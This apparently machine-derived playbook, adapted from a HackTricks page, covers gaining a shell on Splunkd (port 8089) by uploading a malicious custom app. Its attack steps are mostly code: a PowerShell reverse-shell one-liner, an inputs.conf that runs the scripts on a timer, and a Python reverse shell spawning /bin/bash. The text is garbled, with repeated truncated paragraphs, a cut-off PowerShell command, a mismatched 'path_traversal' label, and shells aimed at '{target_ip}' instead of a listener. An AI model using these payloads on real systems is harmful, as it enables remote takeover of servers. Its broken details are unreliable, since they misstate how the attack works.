# 8089 - Pentesting Splunkd

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-921378FAB8868BC2`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/8089-splunkd.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/8089-splunkd.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Splunk is a log analytics tool that plays a crucial role in gathering, analyzing, and visualizing data. While its initial purpose was not to serve as a SIEM (Security Information and Event Management) tool, it has gained popularity in the realm of security monitoring and business analytics. Splunk deployments are frequently utilized to store sensitive data and can serve as a valuable source of information for potential attackers if they manage to compromise the system. Default port: 8089 {% hint style="info" %} The Splunk web server runs by default on port 8000. {% endhint %}

## Concept

Splunk is a log analytics tool that plays a crucial role in gathering, analyzing, and visualizing data. While its initial purpose was not to serve as a SIEM (Security Information and Event Management) tool, it has gained popularity in the realm of security monitoring and business analytics. Splunk deployments are frequently utilized to store sensitive data and can serve as a valuable source of information for potential attackers if they manage to compromise the system. Default port: 8089 {% hint style="info" %} The Splunk web server runs by default on port 8000. {% endhint %}

## Objective

Reproduce the documented solution for 8089 - Pentesting Splunkd and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Create Custom Application
- Create Custom Application (command 2)
- Create Custom Application (command 3)

## Tools

netcat, socat, python, file

## Phases

### analysis: **Basic Information**

Splunk is a log analytics tool that plays a crucial role in gathering, analyzing, and visualizing data. While its initial purpose was not to serve as a SIEM (Security Information and Event Management) tool, it has gained popularity in the realm of security monitoring and business analytics. Splunk deployments are frequently utilized to store sensitive data and can serve as a valuable source of information for potential attackers if they manage to compromise the system. Default port: 8089 {% hint

**Expected:** PORT     STATE SERVICE VERSION
8089/tcp open  http    Splunkd httpd

### analysis: Create Custom Application

A custom application can run Python, Batch, Bash, or PowerShell scripts.\ Note that Splunk comes with Python installed, so even in Windows systems you will be able to run python code. You can use this Splunk package to assist us. The bin directory in this repo has examples for Python and PowerShell. Let's walk through this step-by-step. To achieve this, we first need to create a custom Splunk application using the following directory structure: The bin directory will contain any scripts that we

Documented artifact:
tree splunk_shell/

splunk_shell/
├── bin
└── default

### analysis: Create Custom Application (command 2)

A custom application can run Python, Batch, Bash, or PowerShell scripts.\ Note that Splunk comes with Python installed, so even in Windows systems you will be able to run python code. You can use this Splunk package to assist us. The bin directory in this repo has examples for Python and PowerShell. Let's walk through this step-by-step. To achieve this, we first need to create a custom Splunk application using the following directory structure: The bin directory will contain any scripts that we

```bash
$client = New-Object System.Net.Sockets.TCPClient('{target_ip}',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close(
```

### analysis: Create Custom Application (command 3)

A custom application can run Python, Batch, Bash, or PowerShell scripts.\ Note that Splunk comes with Python installed, so even in Windows systems you will be able to run python code. You can use this Splunk package to assist us. The bin directory in this repo has examples for Python and PowerShell. Let's walk through this step-by-step. To achieve this, we first need to create a custom Splunk application using the following directory structure: The bin directory will contain any scripts that we

```bash
cat inputs.conf

[script://./bin/rev.py]
disabled = 0
interval = 10
sourcetype = shell

[script://.\bin\run.bat]
disabled = 0
sourcetype = shell
interval = 10
```

### analysis: Linux

If we were dealing with a Linux host, we would need to edit the rev.py Python script before creating the tarball and uploading the custom malicious app. The rest of the process would be the same, and we would get a reverse shell connection on our Netcat listener and be off to the races.

**Expected:** import sys,socket,os,pty

ip="{target_ip}"
port="443"
s=socket.socket()
s.connect((ip,int(port)))
[os.dup2(s.fileno(),fd) for fd in (0,1,2)]
pty.spawn('/bin/bash')

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/8089-splunkd.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/8089-splunkd.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
